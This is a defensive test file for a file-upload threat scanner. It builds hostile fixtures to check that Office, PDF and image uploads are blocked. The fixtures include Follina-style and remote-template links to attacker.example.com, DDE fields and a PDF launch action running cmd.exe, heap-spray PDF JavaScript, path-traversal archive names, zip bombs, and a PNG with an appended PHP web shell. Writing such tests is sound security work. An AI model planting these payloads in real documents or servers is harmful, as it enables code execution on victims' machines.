import { deflateRawSync, deflateSync } from 'node:zlib';

import { PDFDocument } from 'pdf-lib';
import { describe, expect, it } from 'vitest';

import { scanFile, type ThreatCode } from '@/lib/file-scan';
import { blankFile } from '@/modules/files/blank-files';

// --- A minimal ZIP writer, so each test builds exactly the package it needs. ---

type Part = { name: string; data: string | Uint8Array; store?: boolean; flags?: number };

function zip(parts: Part[], options: { trailing?: Uint8Array } = {}): Uint8Array {
  const local: Buffer[] = [];
  const central: Buffer[] = [];
  let offset = 0;
  for (const part of parts) {
    const raw = typeof part.data === 'string' ? Buffer.from(part.data) : Buffer.from(part.data);
    const body = part.store ? raw : deflateRawSync(raw);
    const name = Buffer.from(part.name);
    const header = Buffer.alloc(30);
    header.writeUInt32LE(0x04034b50, 0);
    header.writeUInt16LE(20, 4);
    header.writeUInt16LE(part.flags ?? 0, 6);
    header.writeUInt16LE(part.store ? 0 : 8, 8);
    header.writeUInt32LE(body.length, 18);
    header.writeUInt32LE(raw.length, 22);
    header.writeUInt16LE(name.length, 26);
    local.push(header, name, body);
    const entry = Buffer.alloc(46);
    entry.writeUInt32LE(0x02014b50, 0);
    entry.writeUInt16LE(20, 4);
    entry.writeUInt16LE(20, 6);
    entry.writeUInt16LE(part.flags ?? 0, 8);
    entry.writeUInt16LE(part.store ? 0 : 8, 10);
    entry.writeUInt32LE(body.length, 20);
    entry.writeUInt32LE(raw.length, 24);
    entry.writeUInt16LE(name.length, 28);
    entry.writeUInt32LE(offset, 42);
    central.push(entry, name);
    offset += header.length + name.length + body.length;
  }
  const directory = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(parts.length, 8);
  end.writeUInt16LE(parts.length, 10);
  end.writeUInt32LE(directory.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...local, directory, end, Buffer.from(options.trailing ?? [])]);
}

const WORD_TYPES = `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`;
const ROOT_RELS = `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`;
const body = (inner = '<w:p><w:r><w:t>Opening hours</w:t></w:r></w:p>') =>
  `<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${inner}</w:body></w:document>`;
const docRels = (relationships: string) =>
  `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${relationships}</Relationships>`;

function word(extra: Part[] = [], options: { types?: string; document?: string } = {}) {
  return zip([
    { name: '[Content_Types].xml', data: options.types ?? WORD_TYPES },
    { name: '_rels/.rels', data: ROOT_RELS },
    { name: 'word/document.xml', data: options.document ?? body() },
    ...extra,
  ]);
}

function threat(bytes: Uint8Array, type: string): ThreatCode | null {
  const verdict = scanFile(bytes, type);
  return verdict.safe ? null : verdict.threat;
}

describe('upload threat scan: Office files', () => {
  it('passes the blank Word, Excel and PowerPoint files the library creates', () => {
    expect(threat(blankFile('docx'), 'docx')).toBeNull();
    expect(threat(blankFile('xlsx'), 'xlsx')).toBeNull();
    expect(threat(blankFile('pptx'), 'pptx')).toBeNull();
  });

  it('passes a plain document with an ordinary web link', () => {
    const rels = docRels(
      '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/terms" TargetMode="External"/>',
    );
    expect(threat(word([{ name: 'word/_rels/document.xml.rels', data: rels }]), 'docx')).toBeNull();
  });

  it('blocks macros, even in a macro-enabled file renamed to .docx', () => {
    expect(threat(word([{ name: 'word/vbaProject.bin', data: 'macro' }]), 'docx')).toBe('macro');
    const renamed = WORD_TYPES.replace(
      'wordprocessingml.document.main+xml',
      'ms-word.document.macroEnabled.main+xml',
    );
    expect(threat(word([], { types: renamed }), 'docx')).toBe('macro');
  });

  it('blocks Excel 4 macro sheets and ActiveX controls', () => {
    expect(threat(word([{ name: 'xl/macrosheets/sheet1.xml', data: '<x/>' }]), 'docx')).toBe(
      'macro',
    );
    expect(threat(word([{ name: 'word/activeX/activeX1.xml', data: '<x/>' }]), 'docx')).toBe(
      'activex',
    );
  });

  it('blocks embedded OLE objects and programs', () => {
    expect(threat(word([{ name: 'word/embeddings/oleObject1.bin', data: 'ole' }]), 'docx')).toBe(
      'embedded_object',
    );
    expect(threat(word([{ name: 'word/media/setup.exe', data: 'x' }]), 'docx')).toBe(
      'embedded_program',
    );
  });

  it('checks an embedded workbook the same way as the document around it', () => {
    const clean = word([
      { name: 'word/embeddings/Microsoft_Excel_Worksheet.xlsx', data: blankFile('xlsx') },
    ]);
    expect(threat(clean, 'docx')).toBeNull();
    const inner = word([{ name: 'word/vbaProject.bin', data: 'macro' }]);
    const dirty = word([{ name: 'word/embeddings/Package.docx', data: inner }]);
    expect(threat(dirty, 'docx')).toBe('macro');
  });

  it('blocks a remote template and other content loaded from outside on open', () => {
    const template = docRels(
      '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example.com/t.dotm" TargetMode="External"/>',
    );
    expect(threat(word([{ name: 'word/_rels/settings.xml.rels', data: template }]), 'docx')).toBe(
      'external_content',
    );
    const follina = docRels(
      '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="mhtml:https://attacker.example.com/x.html!x-usc:https://attacker.example.com/x.html" TargetMode="External"/>',
    );
    expect(threat(word([{ name: 'word/_rels/document.xml.rels', data: follina }]), 'docx')).toBe(
      'external_content',
    );
    const scheme = docRels(
      '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="ms-msdt:/id PCWDiagnostic" TargetMode="External"/>',
    );
    expect(threat(word([{ name: 'word/_rels/document.xml.rels', data: scheme }]), 'docx')).toBe(
      'external_content',
    );
  });

  it('blocks DDE fields, also when split across runs', () => {
    const split = body(
      '<w:p><w:r><w:instrText> DD</w:instrText></w:r><w:r><w:instrText>EAUTO c:\\\\windows\\\\system32\\\\cmd.exe</w:instrText></w:r></w:p>',
    );
    expect(threat(word([], { document: split }), 'docx')).toBe('dde');
    const simple = body('<w:fldSimple w:instr="DDE cmd /c calc"/>');
    expect(threat(word([], { document: simple }), 'docx')).toBe('dde');
    const plain = body('<w:p><w:r><w:t>DDE is an old Windows feature.</w:t></w:r></w:p>');
    expect(threat(word([], { document: plain }), 'docx')).toBeNull();
  });

  it('blocks paths that escape the package', () => {
    expect(threat(word([{ name: '../../evil.xml', data: '<x/>' }]), 'docx')).toBe('path_trick');
    expect(threat(word([{ name: 'C:/evil.xml', data: '<x/>' }]), 'docx')).toBe('path_trick');
  });

  it('blocks a zip bomb', () => {
    const bomb = word([{ name: 'word/media/big.xml', data: new Uint8Array(30 * 1024 * 1024) }]);
    expect(threat(bomb, 'docx')).toBe('zip_bomb');
  });

  it('blocks data riding along after the archive, and a password-protected archive', () => {
    const trailing = zip(
      [
        { name: '[Content_Types].xml', data: WORD_TYPES },
        { name: 'word/document.xml', data: body() },
      ],
      { trailing: Buffer.from('MZ-payload') },
    );
    expect(threat(trailing, 'docx')).toBe('hidden_data');
    expect(threat(word([{ name: 'word/secret.xml', data: '<x/>', flags: 1 }]), 'docx')).toBe(
      'encrypted_archive',
    );
  });

  it('refuses a file that is not the Office type its name claims', () => {
    expect(threat(blankFile('xlsx'), 'docx')).toBe('not_valid');
    expect(threat(new Uint8Array([0x50, 0x4b, 0x03, 0x04, 1, 2, 3]), 'docx')).toBe('not_valid');
  });
});

describe('upload threat scan: PDF', () => {
  async function pdf(edit?: (doc: PDFDocument) => void, useObjectStreams = true) {
    const doc = await PDFDocument.create();
    doc.addPage([200, 200]).drawText('unescape( /JS and /Launch as words on the page', {
      x: 10,
      y: 100,
      size: 6,
    });
    edit?.(doc);
    return doc.save({ useObjectStreams });
  }

  it('passes an ordinary PDF, whose page text mentions the dangerous words', async () => {
    expect(threat(await pdf(), 'pdf')).toBeNull();
    expect(threat(await pdf(undefined, false), 'pdf')).toBeNull();
  });

  it('passes form logic of the kind government forms use', async () => {
    const form = (doc: PDFDocument) =>
      doc.addJavaScript(
        'form',
        'app.runtimeHighlight = true; if (!event.value) app.alert("Required"); app.launchURL("https://example.com/help", true);',
      );
    expect(threat(await pdf(form), 'pdf')).toBeNull();
  });

  it('blocks attack scripts, also packed in a compressed object stream', async () => {
    const spray = (doc: PDFDocument) =>
      doc.addJavaScript('x', 'var s = unescape("%u0c0c%u0c0c"); while (s.length < 1e6) s += s;');
    expect(threat(await pdf(spray, true), 'pdf')).toBe('pdf_script');
    expect(threat(await pdf(spray, false), 'pdf')).toBe('pdf_script');
    const drop = (doc: PDFDocument) =>
      doc.addJavaScript('x', 'this.exportDataObject({ cName: "a", nLaunch: 2 });');
    expect(threat(await pdf(drop), 'pdf')).toBe('pdf_script');
    const hidden = (doc: PDFDocument) =>
      doc.addJavaScript('x', 'eval(String.fromCharCode(97, 112, 112));');
    expect(threat(await pdf(hidden), 'pdf')).toBe('pdf_script');
  });

  it('reads script code kept in a separate stream, and leaves page drawing alone', () => {
    const code = 'var x = unescape("%u9090%u9090");';
    const attack = Buffer.from(
      `%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /JavaScript /JS 2 0 R >> >>\nendobj\n2 0 obj\n<< /Length ${code.length} >>\nstream\n${code}\nendstream\nendobj\n%%EOF\n`,
    );
    expect(threat(attack, 'pdf')).toBe('pdf_script');
    const page = 'BT (unescape\\(%u9090%u9090) Tj ET';
    const harmless = Buffer.from(
      `%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert\\("Hi"\\)) >> >>\nendobj\n2 0 obj\n<< /Length ${page.length} >>\nstream\n${page}\nendstream\nendobj\n%%EOF\n`,
    );
    expect(threat(harmless, 'pdf')).toBeNull();
  });

  it('blocks launch actions, also written with #xx escapes', () => {
    const file = Buffer.from(
      '%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /L#61unch /F (cmd.exe) >> >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n',
    );
    expect(threat(file, 'pdf')).toBe('pdf_action');
  });

  it('checks attached files by what they contain', async () => {
    const note = await pdf((doc) =>
      doc.attach(Buffer.from('Opening hours: 9 to 5'), 'note.txt', { mimeType: 'text/plain' }),
    );
    expect(threat(note, 'pdf')).toBeNull();
    const program = Buffer.concat([
      Buffer.from('MZ'),
      Buffer.alloc(62),
      Buffer.from('This program cannot be run in DOS mode.'),
    ]);
    const dropper = await pdf((doc) =>
      doc.attach(program, 'invoice.exe', { mimeType: 'application/octet-stream' }),
    );
    expect(threat(dropper, 'pdf')).toBe('embedded_program');
    const macro = await pdf((doc) =>
      doc.attach(Buffer.from(word([{ name: 'word/vbaProject.bin', data: 'x' }])), 'a.docx', {
        mimeType: 'application/octet-stream',
      }),
    );
    expect(threat(macro, 'pdf')).toBe('macro');
    const page = await pdf((doc) =>
      doc.attach(Buffer.from('<html><body>Sign in</body></html>'), 'login.html', {
        mimeType: 'text/html',
      }),
    );
    expect(threat(page, 'pdf')).toBe('web_content');
  });

  it('blocks a file hidden after the end of the PDF', async () => {
    const base = await pdf();
    const smuggled = Buffer.concat([Buffer.from(base), Buffer.from('PK\x03\x04payload')]);
    expect(threat(smuggled, 'pdf')).toBe('hidden_data');
  });

  it('blocks a compressed stream that expands without end', () => {
    const bomb = deflateSync(Buffer.alloc(60 * 1024 * 1024));
    const file = Buffer.concat([
      Buffer.from(
        `%PDF-1.7\n1 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length ${bomb.length} >>\nstream\n`,
      ),
      bomb,
      Buffer.from('\nendstream\nendobj\n%%EOF\n'),
    ]);
    expect(threat(file, 'pdf')).toBe('zip_bomb');
  });
});

describe('upload threat scan: pictures and any file', () => {
  const png = () => {
    const signature = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    const chunk = (type: string, data: Buffer) => {
      const length = Buffer.alloc(4);
      length.writeUInt32BE(data.length);
      return Buffer.concat([length, Buffer.from(type), data, Buffer.alloc(4)]);
    };
    return Buffer.concat([
      signature,
      chunk('IHDR', Buffer.alloc(13)),
      chunk('IDAT', Buffer.alloc(20)),
      chunk('IEND', Buffer.alloc(0)),
    ]);
  };
  const jpeg = () =>
    Buffer.from([
      0xff, 0xd8, 0xff, 0xe0, 0x00, 0x04, 0, 0, 0xff, 0xda, 0x00, 0x02, 1, 2, 3, 0xff, 0xd9,
    ]);

  it('passes plain pictures, and a phone picture with a harmless trailer', () => {
    expect(threat(png(), 'png')).toBeNull();
    expect(threat(jpeg(), 'image/jpeg')).toBeNull();
    expect(threat(Buffer.concat([jpeg(), Buffer.from('SEFH vendor data')]), 'jpg')).toBeNull();
  });

  it('blocks an archive, a PDF or a script hidden after the picture', () => {
    expect(threat(Buffer.concat([png(), Buffer.from('PK\x03\x04data')]), 'png')).toBe(
      'hidden_data',
    );
    expect(threat(Buffer.concat([jpeg(), Buffer.from('%PDF-1.4 ...')]), 'jpg')).toBe('hidden_data');
    expect(threat(Buffer.concat([png(), Buffer.from('<?php system($_GET[1]); ?>')]), 'png')).toBe(
      'web_content',
    );
  });

  it('blocks a Windows program, whatever it is named', () => {
    const program = Buffer.concat([
      Buffer.from('MZ'),
      Buffer.alloc(62),
      Buffer.from('This program cannot be run in DOS mode.'),
    ]);
    expect(threat(program, 'pdf')).toBe('embedded_program');
    expect(threat(program, 'png')).toBe('embedded_program');
  });

  it('explains a block in words a person can act on', () => {
    const verdict = scanFile(word([{ name: 'word/vbaProject.bin', data: 'x' }]), 'docx');
    expect(verdict.safe).toBe(false);
    if (!verdict.safe)
      expect(verdict.message).toMatch(/blocked for your safety: it contains macros/);
  });
});
